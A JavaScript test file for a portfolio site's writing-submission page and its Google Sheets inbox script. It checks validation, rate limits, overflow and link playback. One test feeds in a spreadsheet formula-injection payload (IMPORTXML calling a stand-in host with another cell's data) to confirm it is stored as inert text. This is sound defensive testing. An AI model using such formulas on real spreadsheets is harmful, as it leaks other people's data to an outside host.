/* Start the site with NEXT_PUBLIC_SUBMIT_INBOX=https://inbox.test/exec. The
   real inbox script answers here, with a list in place of the Google Sheet. */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFile } from 'node:fs/promises'
import vm from 'node:vm'
import { chromium } from 'playwright'

const site = process.env.PORTFOLIO_URL ?? 'http://localhost:3000'
const source = await readFile(new URL('./submit-inbox.gs', import.meta.url), 'utf8')
function inbox() {
  const tab = rows => ({ getLastRow: () => rows.length, appendRow: row => rows.push([...row]) })
  const rows = [], overflow = [], memory = {}, cache = {}, tabs = [tab(rows)]
  const book = { getSheets: () => tabs, getSheetByName: () => tabs[1] ?? null, insertSheet: (_, at) => tabs[at] = tab(overflow) }
  const script = vm.createContext({
    console: { error() {} },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: text => ({ setMimeType: () => text }) },
    CacheService: { getScriptCache: () => ({ get: key => cache[key] ?? null, put: (key, value) => { cache[key] = value } }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: key => memory[key] ?? null, setProperty: (key, value) => { memory[key] = value } }) },
    SpreadsheetApp: { getActiveSpreadsheet: () => book },
    Utilities: { formatDate: () => '2026-12-28' },
  })
  vm.runInContext(source, script)
  const post = contents => script.doPost({ postData: { contents } })
  let n = 0
  const answer = entry => JSON.parse(post(JSON.stringify({ text: 'hi', email: `n${n++}@x.test`, theme: 'dark', data: 'abc', ...entry })))
  return { rows, overflow, post, answer, sends: entry => answer(entry).ok }
}

test('the inbox only takes entries, and never runs one as a formula', () => {
  const { rows, overflow, sends, post } = inbox()
  assert.ok(sends({ text: '=IMPORTXML("https://x.test/?"&B2)', email: 'a@x.test' }))
  assert.deepEqual(rows[1], ['2026-12-28', '\'=IMPORTXML("https://x.test/?"&B2)', 'https://defne.io/word2visual#poem-dark=abc', '\'a@x.test'])
  for (const bad of [{ text: ' ' }, { text: '\u200b\u{e0041}' }, { text: 5 }, { text: 'a'.repeat(1001) }, { theme: 'x"' }, { email: undefined }, { email: 'me' }, { email: '=A1@x.test' }, { email: 'a@x.test, b@x.test' }, { data: '"&B2' }, { data: 'a'.repeat(20001) }]) assert.equal(sends(bad), false)
  assert.equal(post('not json'), '{"ok":false,"later":false}')
  // what can't be seen is taken out
  assert.ok(sends({ text: 'h\u{e0041}i\u202e ❤️👩‍💻' }))
  assert.equal(rows[2][1], "'hi ❤️👩‍💻")
  assert.equal(rows.length, 3)
  // five from one email, however it is written
  const { answer } = inbox()
  for (let i = 0; i < 5; i++) assert.ok(answer({ email: `Me+${i}@x.test` }).ok)
  assert.deepEqual(answer({ email: 'me@x.test' }), { ok: false, later: true })
  // a flood fills the first tab, and somebody else's entry is still kept
  for (let i = 0; i < 400; i++) sends({})
  assert.equal(rows.length, 301)
  assert.ok(sends({ text: 'a real one' }))
  assert.equal(overflow.at(-1)[1], "'a real one")
  for (let i = 0; i < 5000; i++) sends({})
  assert.equal(rows.length + overflow.length, 5002)
})

test('an entry is sent once, and its link plays it back', { timeout: 90_000 }, async t => {
  const browser = await chromium.launch()
  t.after(() => browser.close())
  const page = await (await browser.newContext({ colorScheme: 'dark', reducedMotion: 'reduce', viewport: { width: 900, height: 600 } })).newPage()
  page.setDefaultTimeout(15_000)
  const { rows, post } = inbox(), errors = []
  let down = true
  page.on('pageerror', error => errors.push(error.message))
  await page.route('https://inbox.test/**', route => {
    const headers = route.request().headers()
    assert.ok(!headers.cookie && !headers.referer)
    return down ? route.abort() : route.fulfill({ headers: { 'access-control-allow-origin': '*' }, body: post(route.request().postData()) })
  })
  await page.goto(site + '/word2visual')
  await page.getByRole('link', { name: 'submit writing' }).click()
  await page.waitForURL(site + '/submit')
  await page.waitForFunction(() => document.activeElement?.matches('[data-story]'))
  const button = name => page.getByRole('button', { name, exact: true }), status = page.getByRole('status')
  assert.equal(await button('send').count(), 0)
  const text = 'my blue bike got stolen '
  // a word that was taken back is never sent
  await page.keyboard.type('pink ')
  await page.locator('[data-key^="pink"][aria-pressed=true]').waitFor()
  for (let i = 0; i < 5; i++) await page.keyboard.press('Backspace')
  await page.keyboard.type(text)
  await page.mouse.move(40, 200)
  await page.mouse.move(60, 400, { steps: 5 })

  // it needs an email
  const email = page.getByLabel('Your email')
  await button('send').click()
  assert.ok(await email.evaluate(el => el.matches(':invalid:focus')))
  await email.fill('me@x.test')
  // a failed try keeps the writing
  await button('send').click()
  await status.getByText('Couldn’t send it').waitFor()
  assert.equal(await page.locator('[data-story]').textContent(), text)
  down = false
  await button('send').click()
  await status.getByText('Sent. Thank you.').waitFor()
  assert.equal(rows.length, 2)
  assert.equal(rows[1][1], "'" + text)
  assert.equal(rows[1][3], "'me@x.test")
  assert.equal(await button('send').count(), 0)

  // the same words and mouse moves, from the link in the sheet
  const link = new URL(rows[1][2]), sent = await page.context().newPage()
  sent.setDefaultTimeout(15_000)
  await sent.goto(site + link.pathname + link.hash)
  await sent.locator('[data-shared] [data-story]').waitFor()
  assert.equal(await sent.locator('[data-story]').textContent(), text)
  assert.equal(await sent.locator('main').getAttribute('data-theme'), 'dark')
  const { strokes, on } = await sent.evaluate(async data => {
    const bytes = Uint8Array.from(atob(data.replaceAll('-', '+').replaceAll('_', '/')), c => c.charCodeAt(0))
    return JSON.parse(await new Response(new Blob([bytes]).stream().pipeThrough(new DecompressionStream('deflate-raw'))).text())
  }, link.hash.split('=')[1])
  assert.ok(strokes.length)
  assert.deepEqual(on, ['blue#0'])

  await button('write another').click()
  await page.waitForFunction(() => !document.querySelector('[data-story]').textContent && document.activeElement?.matches('[data-story]'))
  await page.keyboard.insertText('a'.repeat(1001))
  await status.getByText('too long').waitFor()
  assert.equal(await button('send').count(), 0)
  assert.deepEqual(errors, [])
})
